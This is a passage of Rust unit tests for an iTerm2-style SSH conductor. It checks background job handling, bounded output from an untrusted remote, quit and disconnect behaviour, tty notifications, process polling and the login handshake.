        assert_eq!(c.completed, [(Purpose::Uname, Vec::new(), -2)]);
        assert_eq!(c.background_pids(), [4244]);
        c.handle_side("Linux", 4244, 1, 0);
        c.handle_terminate(4244, 0, 0);
        assert_eq!(c.completed.len(), 2);
        assert_eq!(c.completed[1], (Purpose::Uname, b"Linux".to_vec(), 0));
        assert_eq!(c.uname.as_deref(), Some("Linux"));

        // Hostname: status 0 and non-empty only, trimmed.
        let mut c = framing();
        start_job(&mut c, "hostname -f", Purpose::Hostname, "5000");
        c.handle_side("box.example.com\n", 5000, 1, 0);
        c.handle_terminate(5000, 0, 0);
        assert_eq!(c.discovered_hostname.as_deref(), Some("box.example.com"));
        assert_eq!(c.take_effects(), [], "the hostname does not change the state");
        start_job(&mut c, "hostname -f", Purpose::Hostname, "5001");
        c.handle_terminate(5001, 0, 0);
        start_job(&mut c, "hostname -f", Purpose::Hostname, "5002");
        c.handle_side("other", 5002, 1, 0);
        c.handle_terminate(5002, 1, 0);
        assert_eq!(c.discovered_hostname.as_deref(), Some("box.example.com"));

        // Unknown pids change nothing.
        let mut c = framing();
        c.handle_side("x", 9, 1, 0);
        c.handle_terminate(9, 0, 0);
        assert!(c.completed.is_empty() && c.background_pids().is_empty() && c.take_effects().is_empty());

        // A pid line that is not an integer adds nothing; an abort does nothing.
        start_job(&mut c, "uname -s", Purpose::Uname, "oops");
        start_job(&mut c, "uname -s", Purpose::Uname, "");
        assert!(c.background_pids().is_empty());
        c.run_remote_command("uname -s", Purpose::Uname);
        c.handle_unhook();
        assert!(c.background_pids().is_empty() && c.completed.is_empty());

        // A framed pid of 0 completes at once with -1 and writes nothing (CR:73-76).
        let mut c = framing();
        c.framed_pid = Some(0);
        c.run_remote_command("uname -s", Purpose::Uname);
        assert_eq!(c.completed, [(Purpose::Uname, Vec::new(), -1)]);
        assert_eq!(c.take_effects(), []);
        assert_eq!(c.in_flight(), None);
    }

    #[test]
    fn background_jobs_are_bounded() {
        // The autopoll and notif pids are the framer's own channels, never a job.
        let mut c = framing();
        start_job(&mut c, "x", Purpose::Ignore, &AUTOPOLL_PID.to_string());
        start_job(&mut c, "x", Purpose::Ignore, &NOTIF_PID.to_string());
        assert!(c.background_pids().is_empty());
        // A remote that answers with pid lines forever keeps 256 jobs.
        for pid in 1..=300 {
            start_job(&mut c, "x", Purpose::Ignore, &pid.to_string());
        }
        assert_eq!(c.background_pids().len(), 256);
        // One job's output stops growing at 1 MiB; the job still completes.
        let mut c = framing();
        start_job(&mut c, "x", Purpose::Ignore, "7");
        let piece = "a".repeat(64 * 1024);
        for _ in 0..40 {
            c.handle_side(&piece, 7, 1, 0);
        }
        c.handle_terminate(7, 0, 0);
        assert_eq!(c.completed.len(), 1);
        assert_eq!(c.completed[0].1.len(), 1024 * 1024);
    }

    #[test]
    fn job_output_has_a_total_per_conductor() {
        let mut c = framing();
        for pid in 1..=20 {
            start_job(&mut c, "x", Purpose::Ignore, &pid.to_string());
        }
        let piece = "a".repeat(1024 * 1024);
        for pid in 1..=20 {
            c.handle_side(&piece, pid, 1, 0);
        }
        let held: usize = c.background_jobs.values().map(|j| j.output.len()).sum();
        assert_eq!(held, super::JOBS_OUTPUT_MAX, "16 of the 20 MiB are kept");
        assert_eq!(c.background_jobs[&17].output.len(), 0, "the jobs past the total keep nothing");
        // No job holds more room than its share: a job at its cap owns exactly the cap.
        assert!(c.background_jobs[&1].output.capacity() <= super::JOB_OUTPUT_MAX);
        // A job that ends gives its share back.
        c.handle_terminate(1, 0, 0);
        c.handle_side("xyz", 17, 1, 0);
        assert_eq!(c.background_jobs[&17].output, "xyz");
        // The totals stay right when a job is replaced by a new one with its pid.
        c.handle_side("q", 2, 1, 0);
        let before: usize = c.background_jobs.values().map(|j| j.output.len()).sum();
        assert!(before <= super::JOBS_OUTPUT_MAX);
    }

    #[test]
    fn job_output_is_counted_as_it_comes() {
        // A remote that streams lone newlines on a job: each is a piece of its own.
        let mut c = framing();
        start_job(&mut c, "x", Purpose::Ignore, "7");
        let n = (1 << 20) + 4096;
        let t0 = Instant::now();
        for _ in 0..n {
            c.handle_side("\n", 7, 1, 0);
        }
        assert!(t0.elapsed() < Duration::from_secs(5), "{:?}", t0.elapsed());
        c.handle_terminate(7, 0, 0);
        assert_eq!(c.completed[0].1, vec![b'\n'; 1024 * 1024], "1 MiB kept, the rest dropped");
    }

    #[test]
    fn the_framed_pid_is_never_a_job() {
        // A `run` answered with the framed shell's pid would be a job that never completes
        // (its terminate is the shell's `quit`).
        let mut c = framing();
        start_job(&mut c, "x", Purpose::Ignore, "100");
        assert!(c.background_pids().is_empty());
        start_job(&mut c, "x", Purpose::Ignore, "101");
        assert_eq!(c.background_pids(), [101]);
    }

    #[test]
    fn quit_follows_iterm2() {
        // `CD:1822-1843`: queued and in-flight work is canceled without a stale handler, the
        // state is ground, and the framer's own `quit` goes out (ad80b196b).
        let mut c = framing();
        c.send_keys(b"x");
        c.take_effects();
        c.run_remote_command("uname -s", Purpose::Uname);
        assert!(c.written_and_queued().count() >= 2, "one in flight, one behind it");
        c.quit();
        assert_eq!(
            c.take_effects(),
            [
                Effect::Write(framer_cmd(&["quit"])),
                Effect::Deregistered { guid: c.guid.clone() },
                Effect::Quit,
                Effect::StateChanged,
            ]
        );
        assert_eq!(c.written_and_queued().map(|x| x.command.clone()).collect::<Vec<_>>(), [Command::FramerQuit], "only the quit is left");
        assert!(c.completed.is_empty(), "the Uname handler is not fired");
        assert_eq!(c.take_effects(), []);
        // A restored one, which has no line prefix, sends the same.
        let mut c = Conductor::from_json(&framing().json()).expect("restores");
        assert!(c.framing() && c.line_prefix.is_empty());
        c.quit();
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])]);
        // Still setting up, conductor.sh reads the pre-framer one; restored without a framer,
        // nothing does.
        let mut c = Conductor::new(Setup::default(), None, "P");
        c.quit();
        assert_eq!(writes(c.take_effects()), [pre_cmd("\u{3}\u{15}P", &["quit"])]);
        let mut c = Conductor::from_json(&Conductor::new(Setup::default(), None, "P").json()).expect("restores");
        c.quit();
        assert!(writes(c.take_effects()).is_empty());
    }

    /// framer.py itself, given what Disconnect and the end of its shell write: it says so and ends.
    #[cfg(unix)]
    #[test]
    fn the_framer_ends_at_the_quit_it_is_sent() {
        use std::io::{Read, Write};
        use std::process::{Command as Run, Stdio};
        if !Run::new("python3").arg("--version").output().is_ok_and(|o| o.status.success()) {
            return;
        }
        let td = crate::test_tmp::TempDir::new("framer-quit");
        let program = td.join("framer.py");
        std::fs::write(&program, framer_code(0)).unwrap();
        // Whether the framer ended by itself after `line`, and what it said.
        let run = |line: &[u8]| {
            let mut child = Run::new("python3").arg(&program).stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::null()).spawn().unwrap();
            let mut stdin = child.stdin.take().unwrap();
            stdin.write_all(line).unwrap();
            let mut out = child.stdout.take().unwrap();
            let (tx, rx) = std::sync::mpsc::channel();
            std::thread::spawn(move || {
                let mut said = Vec::new();
                let mut buf = [0u8; 4096];
                while let Ok(n @ 1..) = out.read(&mut buf) {
                    said.extend_from_slice(&buf[..n]);
                    let _ = tx.send(String::from_utf8_lossy(&said).into_owned());
                }
            });
            let end = std::time::Instant::now() + std::time::Duration::from_secs(20);
            let mut said = String::new();
            while !said.contains("]134;:end ") && std::time::Instant::now() < end {
                said = rx.recv_timeout(std::time::Duration::from_millis(200)).unwrap_or(said);
            }
            // Refused, it goes on reading.
            let wait = if said.contains(" 1 r") { 2 } else { 20 };
            let end = std::time::Instant::now() + std::time::Duration::from_secs(wait);
            let mut ended = None;
            while ended.is_none() && std::time::Instant::now() < end {
                ended = child.try_wait().unwrap();
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
            let _ = child.kill();
            let _ = child.wait();
            (ended.is_some_and(|s| s.success()), said)
        };
        let mut disconnected = framing();
        disconnected.quit();
        let mut exited = framing();
        exited.handle_terminate(100, 0, 0);
        for (what, mut c) in [("disconnect", disconnected), ("exit", exited)] {
            let (ended, said) = run(&writes(c.take_effects()).concat());
            assert!(ended, "{what}: {said:?}");
        }
        // Control: the pre-framer one is a malformed command to it, and it stays.
        let (ended, said) = run(&pre_cmd("\u{3}\u{15}0F6E3A52-7C1B-4D0E-9C55-2B7D1D9C8A11", &["quit"]));
        assert!(!ended && said.contains(" 1 r"), "control: {said:?}");
    }

    #[test]
    fn cancel_all_tells_every_context_canceled() {
        use crate::conductor::Partial;
        let mut c = framing();
        c.send_keys(b"x");
        c.send_keys(b"y");
        c.run_remote_command("uname -s", Purpose::Uname);
        c.take_effects();
        c.cancel_all();
        assert_eq!(c.written_and_queued().count(), 0);
        assert_eq!(c.state(), &State::Ground);
        let canceled = c.updates.iter().filter(|(_, r, _)| *r == Partial::Canceled).count();
        assert_eq!(canceled, 3, "{:?}", c.updates);
        assert!(c.completed.is_empty());
    }

    #[test]
    fn framed_pid_termination_quits() {
        let mut c = framing();
        c.handle_terminate(100, 0, 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["quit"]))]);
        // A remote repeating the terminate does not queue a second quit.
        c.handle_terminate(100, 0, 0);
        assert_eq!(c.take_effects(), []);
        assert_eq!(c.in_flight(), Some(&Command::FramerQuit));
        assert_eq!(c.written_and_queued().count(), 1);
        // Nor does one that repeats it after the answer.
        feed(&mut c, &[Token::Begin("q".into()), end("q", 0, "r")]);
        assert_eq!(c.in_flight(), None);
        c.take_effects();
        c.handle_terminate(100, 0, 0);
        assert_eq!(writes(c.take_effects()), Vec::<Vec<u8>>::new());
        // Disconnect then only cleans up (stricter than iTerm2, which sends another): the framer
        // may be gone, and the shell before it would read a second one.
        c.quit();
        assert_eq!(c.take_effects(), [Effect::Deregistered { guid: c.guid.clone() }, Effect::Quit, Effect::StateChanged]);
        // The other way round, and Disconnect twice.
        let mut c = framing();
        c.quit();
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])]);
        c.handle_terminate(100, 0, 0);
        c.quit();
        assert_eq!(writes(c.take_effects()), Vec::<Vec<u8>>::new());
        // A framer that was asked for its state again is a new conductor, and gets its own.
        let mut c = Conductor::from_recovery(&finished(100, vec![]), None);
        c.did_resynchronize();
        c.take_effects();
        c.quit();
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])], "recovered");
        // Behind a command still in flight it waits its turn, once.
        let mut c = framing();
        c.run_remote_command("uname -s", Purpose::Uname);
        c.take_effects();
        c.handle_terminate(100, 0, 0);
        c.handle_terminate(100, 0, 0);
        assert_eq!(c.written_and_queued().filter(|x| x.command == Command::FramerQuit).count(), 1);
        assert!(writes(c.take_effects()).is_empty());
        feed(&mut c, &[Token::Begin("a".into()), Token::Line("7".into()), end("a", 0, "f")]);
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])], "a repeat does not cancel it");
        // While it still waits it was never sent, so Disconnect sends it.
        let mut c = framing();
        c.run_remote_command("uname -s", Purpose::Uname);
        c.take_effects();
        c.handle_terminate(100, 0, 0);
        c.quit();
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])], "sent for the first time");
        // A restored conductor.
        let mut c = Conductor::from_json(&framing().json()).expect("restores");
        c.handle_terminate(100, 0, 0);
        assert_eq!(writes(c.take_effects()), [framer_cmd(&["quit"])]);
    }

    #[test]
    fn search_notifications_follow_iterm2() {
        let mut c = framing();
        c.take_effects();
        let found = |c: &mut Conductor| -> Vec<String> { c.take_effects().into_iter().filter_map(|e| if let Effect::SearchNotif(s) = e { Some(s) } else { None }).collect() };
        c.handle_side("%notif search S1 {\"a\":1}", NOTIF_PID, 1, 0);
        assert_eq!(found(&mut c), ["S1 {\"a\":1}".to_string()]);
        // Other words and an empty payload yield nothing.
        c.handle_side("%notif searchx S1 {}", NOTIF_PID, 1, 0);
        c.handle_side("%notif search ", NOTIF_PID, 1, 0);
        c.handle_side("%notif tty +echo", NOTIF_PID, 1, 0);
        // P18 at the arm: a bad id, no file, or a payload past NOTIF_MAX never queues.
        c.handle_side("%notif search S/1 {}", NOTIF_PID, 1, 0);
        c.handle_side("%notif search S1", NOTIF_PID, 1, 0);
        c.handle_side(&format!("%notif search S1 {}", "x".repeat(crate::ssh_suggest::NOTIF_MAX + 1)), NOTIF_PID, 1, 0);
        assert!(found(&mut c).is_empty());
    }

    #[test]
    fn tty_notifications_follow_iterm2() {
        let mut c = framing();
        assert_eq!(c.tty, TtyState { echo: true, icanon: true });
        assert!(!c.at_password_prompt());
        c.handle_side("%notif tty -echo +icanon", NOTIF_PID, 1, 0);
        assert!(c.at_password_prompt());
        c.handle_side("%notif tty +echo", NOTIF_PID, 1, 0);
        assert!(!c.at_password_prompt());
        c.handle_side("%notif tty -echo", NOTIF_PID, 1, 0);
        assert!(c.at_password_prompt());
        // -icanon leaves echo as it was and turns the prompt off.
        c.handle_side("%notif tty -icanon", NOTIF_PID, 1, 0);
        assert_eq!(c.tty, TtyState { echo: false, icanon: false });
        assert!(!c.at_password_prompt());
        // Malformed flags are skipped one by one (CD:2650-2679).
        c.handle_side("%notif tty +icanon x +", NOTIF_PID, 1, 0);
        assert_eq!(c.tty, TtyState { echo: false, icanon: true });
        c.handle_side("%notif tty +echo x +", NOTIF_PID, 1, 0);
        assert_eq!(c.tty, TtyState { echo: true, icanon: true });
        c.handle_side("%notif tty -echo x +", NOTIF_PID, 1, 0);
        assert_eq!(c.tty, TtyState { echo: false, icanon: true });
        // A repeated flag does not crash (iTerm2's dictionary would); the last one wins.
        c.handle_side("%notif tty +echo -echo +echo", NOTIF_PID, 1, 0);
        assert!(c.tty.echo);
        // Not a tty notification: the rest is ignored (search is its own effect, tested apart).
        c.handle_side("%notif tty -echo", NOTIF_PID, 1, 0);
        c.handle_side("%notif ttyx +echo", NOTIF_PID, 1, 0);
        c.handle_side("%notif", NOTIF_PID, 1, 0);
        assert_eq!(c.tty, TtyState { echo: false, icanon: true });
        assert!(c.completed.is_empty() && c.take_effects().is_empty());
        assert!(c.completed.is_empty() && c.take_effects().is_empty(), "nothing here writes or runs anything");
    }

    /// The recorded autopoll block, fed through a hook that is past its init line, reaches
    /// `handle_side` piece by piece.
    fn poll_pieces(body: &str) -> Vec<(String, i32)> {
        let mut h = crate::ssh_hook::Hook::default();
        h.feed(&crate::ssh_fixtures::dcs_hook("", "A", "YQ==", "Yg=="), true);
        h.feed(&crate::ssh_fixtures::autopoll("9", body), true).into_iter().map(|o| match o {
            crate::ssh_hook::Out::Side { text, pid, .. } => (text, pid),
            other => panic!("{other:?}"),
        }).collect()
    }

    #[test]
    fn autopoll_follows_iterm2() {
        let mut c = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        assert!(c.processes().is_none(), "not framing: no provider");
        assert_eq!(c.take_effects(), []);
        c.framed_pid = Some(4242);
        // The provider is made at first use and registers the framed pid once (`CD:461-470`).
        assert!(c.processes().is_some());
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["register", "4242"]))]);
        feed(&mut c, &[Token::Begin("a".into()), end("a", 0, "f")]);
        assert!(c.processes().is_some());
        assert_eq!(c.take_effects(), [], "registered once");
        // The text fills the provider only when the "EOF" piece arrives (`CD:2600-2611`), and
        // that re-arms the poll.
        let pieces = poll_pieces("$begin ps\n+4242 1 Ss Mon Sep 27 10:00:00 2026 -zsh\n");
        assert!(pieces.iter().all(|(_, pid)| *pid == AUTOPOLL_PID));
        let eof = pieces.iter().position(|(t, _)| t == "EOF").expect("EOF is a piece of its own");
        assert_eq!(eof, pieces.len() - 2, "the parser's line end follows it");
        for (text, pid) in &pieces[..eof] {
            c.handle_side(text, *pid, 1, 0);
        }
        assert!(c.processes().unwrap().rows().is_empty());
        assert_eq!(c.take_effects(), []);
        c.handle_side("EOF", AUTOPOLL_PID, 1, 0);
        assert_eq!(c.processes().unwrap().rows().len(), 1);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["autopoll"])), Effect::ProcessesChanged]);
        assert!(c.autopoll.is_empty(), "the text is taken");
        feed(&mut c, &[Token::Begin("b".into()), end("b", 0, "f")]);
        // The line end after EOF starts the next block's text (iTerm2's quirk; empty lines
        // are ignored when it is read).
        c.handle_side(&pieces[eof + 1].0, AUTOPOLL_PID, 1, 0);
        assert_eq!(c.autopoll, "\n");
        // A second block starts from nothing.
        c.handle_side("$begin cpu\n=5", AUTOPOLL_PID, 1, 0);
        c.handle_side("EOF", AUTOPOLL_PID, 1, 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["autopoll"]))], "a cpu change alone does not change the jobs");
        assert_eq!(c.processes().unwrap().cpu(), Some(0.05));
        // A hostile block cannot grow the text without bound.
        let chunk = "x".repeat(1 << 20);
        for _ in 0..10 {
            c.handle_side(&chunk, AUTOPOLL_PID, 1, 0);
        }
        assert!(c.autopoll.len() <= super::AUTOPOLL_TEXT_MAX);
        c.handle_side("EOF", AUTOPOLL_PID, 1, 0);
        assert!(c.autopoll.is_empty());
    }

    #[test]
    fn autopoll_rearms_only_once() {
        // A hostile remote sends EOF pieces and never ends the poll command: one autopoll
        // waits at most, never one per EOF.
        let count = |c: &Conductor| c.pending().into_iter().filter(|x| **x == Command::FramerAutopoll).count();
        let mut c = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        c.framed_pid = Some(4242);
        for _ in 0..1000 {
            c.handle_side("EOF", AUTOPOLL_PID, 1, 0);
        }
        assert_eq!(count(&c), 1);
        // Once it ended, the next EOF arms it again (normal operation is unchanged).
        c.cancel_enqueued(&|x| *x == Command::FramerAutopoll);
        while c.in_flight().is_some() {
            feed(&mut c, &[Token::Begin("a".into()), end("a", 0, "f")]);
        }
        assert_eq!(count(&c), 0);
        c.handle_side("EOF", AUTOPOLL_PID, 1, 0);
        assert_eq!(count(&c), 1);
    }

    #[test]
    fn transitive_names_join_the_parents() {
        let row = |pid: i32, ppid: i32, name: &str| format!("+{pid} {ppid} S+ Mon Sep 27 10:00:00 2026 {name}\n");
        let mut parent = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        parent.framed_pid = Some(10);
        parent.processes().unwrap().handle("$begin ps\n+10 1 Ss Mon Sep 27 10:00:00 2026 -bash\n+11 10 S+ Mon Sep 27 10:00:00 2026 ssh\n");
        let mut child = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(parent)), "Q");
        assert!(child.transitive_process_names().is_empty(), "a conductor that does not frame has none (`CD:685`)");
        child.framed_pid = Some(20);
        child.processes().unwrap().handle(&format!("$begin ps\n+20 1 Ss Mon Sep 27 10:00:00 2026 -zsh\n{}", row(21, 20, "/usr/bin/htop")));
        assert_eq!(child.transitive_process_names(), ["htop", "ssh"], "this conductor's, then its parent's (`CD:684-694`)");
        assert!(child.remote_job().is_some());
    }

    /// A conductor driven through getshell, any cd, and pythonversion to a launched framer
    /// (`tweak` runs first, as 14b's injection would set `modified_command_args`); the
    /// effects the runpython reply causes come back with it.
    fn launched(setup: Setup, tweak: impl FnOnce(&mut Conductor)) -> (Conductor, Vec<Effect>) {
        let mut c = Conductor::new(setup, None, "P");
        tweak(&mut c);
        c.start();
        feed(&mut c, &[Token::Begin("1.1".into()), Token::Line("/bin/sh".into()), Token::Line("\n/home/u".into()), end("1.1", 0, "r")]);
        for _ in 0..4 {
            if c.in_flight() == Some(&Command::PythonVersion) {
                break;
            }
            feed(&mut c, &[Token::Begin("1.2".into()), end("1.2", 0, "r")]);
        }
        assert_eq!(c.in_flight(), Some(&Command::PythonVersion));
        c.take_effects();
        feed(&mut c, &[Token::Begin("2.1".into()), Token::Line("Python 3.11.4".into()), end("2.1", 0, "r")]);
        while matches!(c.in_flight(), Some(Command::Setenv { .. })) {
            c.take_effects();
            feed(&mut c, &[Token::Begin("env".into()), end("env", 0, "r")]);
        }
        assert_eq!(c.take_effects(), [Effect::Write(b"\x03\x15PcnVucHl0aG9u\n\n".to_vec())]);
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 0, "0")]);
        let fx = c.take_effects();
        (c, fx)
    }

    /// The framer's reply to the command in flight; what that causes comes back.
    fn answer(c: &mut Conductor, lines: &[&str], status: u8, kind: &str) -> Vec<Effect> {
        let mut tokens = vec![Token::Begin("a".into())];
        tokens.extend(lines.iter().map(|l| Token::Line(l.to_string())));
        tokens.push(end("a", status, kind));
        feed(c, &tokens);
        c.take_effects()
    }

    fn sequence_setup() -> Setup {
        Setup { dcs_id: "D0".into(), sshargs: "-p 22 h".into(), bool_args: "46".into(), client_unique_id: "99".into(), ..Setup::default() }
    }

    #[test]
    fn framing_sequence_follows_iterm2() {
        let (mut c, fx) = launched(sequence_setup(), |_| {});
        assert_eq!(c.uname_command, "uname -s");
        assert!(c.autopoll_enabled);
        assert_eq!(fx, [Effect::Write((framer_code(0) + "\nEOF\n\n").into_bytes()), Effect::Write(framer_cmd(&["save", "dcsID=D0", "sshargs=-p 22 h", "boolArgs=46", "clientUniqueID=99"]))]);
        // Each command goes out only after the previous one's reply (none pipelines).
        let sock = c.it2_proxy.socket_path.clone().unwrap();
        assert_eq!(answer(&mut c, &[], 0, "r"), [Effect::Write(framer_cmd(&["it2listen", &sock]))]);
        assert_eq!(answer(&mut c, &[], 0, "r"), [Effect::StateChanged, Effect::Write(framer_cmd(&["run", "uname -s"]))]);
        assert_eq!(answer(&mut c, &["501"], 0, "r"), [Effect::Write(framer_cmd(&["run", "echo $HOME"]))]);
        assert_eq!(answer(&mut c, &["502"], 0, "r"), [Effect::Write(framer_cmd(&["getenv", "PATH"]))]);
        assert_eq!(c.background_pids(), [501, 502]);
        assert_eq!(answer(&mut c, &["/usr/bin:/bin"], 0, "r"), [Effect::Write(framer_cmd(&["login", "$HOME"]))]);
        assert_eq!(c.environment_variable("PATH"), Some("/usr/bin:/bin"));
        assert!(!c.framing());
        let fx = answer(&mut c, &["4242"], 0, "f");
        assert!(c.framing());
        assert_eq!(c.framed_pid, Some(4242));
        assert_eq!(fx.len(), 5, "{fx:?}");
        assert!(matches!(&fx[0], Effect::Registered { guid, identity } if *guid == c.guid && *identity == c.identity()), "{fx:?}");
        assert_eq!(fx[1..], [Effect::SendInitialText, Effect::StateChanged, Effect::StopQueueingInput, Effect::Write(framer_cmd(&["autopoll"]))]);
        assert_eq!(answer(&mut c, &[], 0, "f"), [Effect::Write(framer_cmd(&["run", "hostname -f"]))]);
        assert_eq!(DISCOVER_HOSTNAME, "hostname -f");
        assert_eq!(answer(&mut c, &["503"], 0, "f"), []);
        c.handle_side("h.example.com\n", 503, 1, 0);
        c.handle_terminate(503, 0, 0);
        assert_eq!(c.discovered_hostname.as_deref(), Some("h.example.com"));
        // The uname and home jobs finish as the remote's shell answers.
        c.handle_side("Linux\n", 501, 1, 0);
        c.handle_terminate(501, 0, 0);
        c.handle_side("/home/u\n", 502, 1, 0);
        c.handle_terminate(502, 0, 0);
        assert_eq!((c.uname.as_deref(), c.home_directory.as_deref()), (Some("Linux"), Some("/home/u")));

        // A configured uname command is the one that runs.
        let (mut c, _) = launched(sequence_setup(), |c| c.uname_command = "uname -a".into());
        answer(&mut c, &[], 0, "r");
        assert_eq!(answer(&mut c, &[], 0, "r"), [Effect::StateChanged, Effect::Write(framer_cmd(&["run", "uname -a"]))]);
    }

    /// The login command a conductor writes for `setup` (and 14b's modified arguments).
    fn login_written(setup: Setup, modified: Option<Vec<String>>) -> Vec<u8> {
        let (mut c, _) = launched(setup, |c| c.modified_command_args = modified);
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &["1"], 0, "r");
        answer(&mut c, &["2"], 0, "r");
        let mut fx = answer(&mut c, &[""], 0, "r");
        assert_eq!(fx.len(), 1, "{fx:?}");
        match fx.remove(0) {
            Effect::Write(bytes) => bytes,
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn the_login_names_its_directory_and_arguments() {
        let parsed = ParsedArgs { command_args: vec!["top".into(), "-d".into(), "1".into()], ..ParsedArgs::default() };
        let with = |dir: Option<&str>| Setup { initial_directory: dir.map(String::from), parsed: parsed.clone(), ..sequence_setup() };
        assert_eq!(login_written(with(Some("/srv")), None), framer_cmd(&["login", "/srv", "PATH=\"$HOME/.iterm2/bin:$PATH\"; export PATH; top -d 1"]));
        assert_eq!(login_written(with(None), None), framer_cmd(&["login", "$HOME", "PATH=\"$HOME/.iterm2/bin:$PATH\"; export PATH; top -d 1"]));
        // 14b's modified arguments replace the parsed ones (`CD:1924-1925`).
        let modified = Some(vec!["-l".to_string()]);
        assert_eq!(login_written(with(Some("/srv")), modified), framer_cmd(&["login", "/srv", "PATH=\"$HOME/.iterm2/bin:$PATH\"; export PATH; '-l'"]));
        assert_eq!(login_written(sequence_setup(), Some(Vec::new())), framer_cmd(&["login", "$HOME"]));
    }

    #[test]
    fn login_failure_follows_iterm2() {
        let at_login = || {
            let (mut c, _) = launched(sequence_setup(), |_| {});
            answer(&mut c, &[], 0, "r");
            answer(&mut c, &[], 0, "r");
            for lines in [&["1"][..], &["2"], &["/bin"]] {
                answer(&mut c, lines, 0, "r");
            }
            assert_eq!(c.in_flight(), Some(&Command::FramerLogin { cwd: "$HOME".into(), args: Vec::new() }));
            c
        };
        let text = "Command failed: [Errno 2] No such file or directory: '/bin/nosh'";
        let mut c = at_login();
        let fx = answer(&mut c, &[text], 1, "r");
        assert_eq!(fx, [Effect::SessionWrite(b"\x03\x15exec_login_shell\n".to_vec()), Effect::Abort(text.into())]);
        assert!(!c.framing());
        // Pieces of the message join with nothing (StringArray.string).
        let mut c = at_login();
        let fx = answer(&mut c, &["Command failed: ", "boom"], 1, "r");
        assert_eq!(fx.last(), Some(&Effect::Abort("Command failed: boom".into())));

        let mut c = at_login();
        let fx = answer(&mut c, &["abc"], 0, "f");
        assert_eq!(fx, [Effect::SessionWrite(b"\x03\x15exec_login_shell\n".to_vec()), Effect::Abort("Invalid process ID from remote: abc".into())]);
        assert_eq!(invalid_pid("abc"), "Invalid process ID from remote: abc");
        assert!(!c.framing() && c.framed_pid.is_none());
        // Nothing registered, and no pid line at all is not a pid either.
        let mut c = at_login();
        let fx = answer(&mut c, &[], 0, "f");
        assert!(!fx.iter().any(|e| matches!(e, Effect::Registered { .. })) && c.framed_pid.is_none(), "{fx:?}");
    }

    #[test]
    fn remote_replies_are_bounded() {
        // A hostile login reply cannot grow the message without end.
        let (mut c, _) = launched(sequence_setup(), |_| {});
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        for lines in [&["1"][..], &["2"], &["/bin"]] {
            answer(&mut c, lines, 0, "r");
        }
        let piece = "x".repeat(64 * 1024);
        let many: Vec<&str> = (0..40).map(|_| piece.as_str()).collect();
        let fx = answer(&mut c, &many, 1, "r");
        let Some(Effect::Abort(reason)) = fx.last() else { panic!("{fx:?}") };
        assert!(reason.len() <= super::REPLY_MAX, "{}", reason.len());
        // A getenv value is kept only when it is a sane size.
        let (mut c, _) = launched(sequence_setup(), |_| {});
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        for lines in [&["1"][..], &["2"]] {
            answer(&mut c, lines, 0, "r");
        }
        answer(&mut c, &[piece.as_str(), piece.as_str()], 0, "r");
        assert_eq!(c.environment_variable("PATH"), None);
        // Only the first line is the value: an oversize first line gives nothing, never the
        // next line (`F:744-750` answers one line).
        let (mut c, _) = launched(sequence_setup(), |_| {});
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        for lines in [&["1"][..], &["2"]] {
            answer(&mut c, lines, 0, "r");
        }
        answer(&mut c, &[piece.as_str(), "/bin"], 0, "r");
        assert_eq!(c.environment_variable("PATH"), None);
    }

    #[test]
    fn the_login_reply_is_capped_at_64_lines() {
        let (mut c, _) = launched(sequence_setup(), |_| {});
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        for lines in [&["1"][..], &["2"], &["/bin"]] {
            answer(&mut c, lines, 0, "r");
        }
        // 64 short lines still fit; the 65th fails the step.
        let lines: Vec<&str> = vec!["y"; 64];
        let fx = answer(&mut c, &lines, 1, "r");
        let Some(Effect::Abort(reason)) = fx.last() else { panic!("{fx:?}") };
        assert!(!reason.contains("too long"), "{reason}");
        let (mut c, _) = launched(sequence_setup(), |_| {});
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        for lines in [&["1"][..], &["2"], &["/bin"]] {
            answer(&mut c, lines, 0, "r");
        }
        let lines: Vec<&str> = vec!["y"; 65];
        let fx = answer(&mut c, &lines, 1, "r");
        let Some(Effect::Abort(reason)) = fx.last() else { panic!("{fx:?}") };
        assert!(reason.contains("too long"), "{reason}");
    }

    #[test]
    fn deregistration_follows_iterm2() {
        let mut c = framing();
        c.fail("x");
        let fx = c.take_effects();
        assert!(matches!(&fx[0], Effect::Deregistered { guid } if *guid == c.guid), "{fx:?}");
        assert_eq!(fx[1..], [Effect::SessionWrite(b"\x03\x15exec_login_shell\n".to_vec()), Effect::Abort("x".into())]);
        // A conductor that never framed was never registered.
        let mut c = Conductor::new(Setup::default(), None, "P");
        c.fail("x");
        assert_eq!(c.take_effects(), [Effect::SessionWrite(b"\x03\x15exec_login_shell\n".to_vec()), Effect::Abort("x".into())]);
        // Each conductor has its own guid.
        assert_ne!(Conductor::new(Setup::default(), None, "P").guid, Conductor::new(Setup::default(), None, "P").guid);
    }

    #[test]
    fn framed_timeout_follows_the_rulings() {
        // Ruling M14-I2, with F19: commands written after the framed pid is set are untimed.
        let t0 = Instant::now();
        let mut c = framing();
        c.fake_now = Some(t0);
        c.send(Command::FramerGetenv("PATH".into()), Handler::Getenv("PATH".into(), None), false);
        c.take_effects();
        assert_eq!(c.deadline(), None);
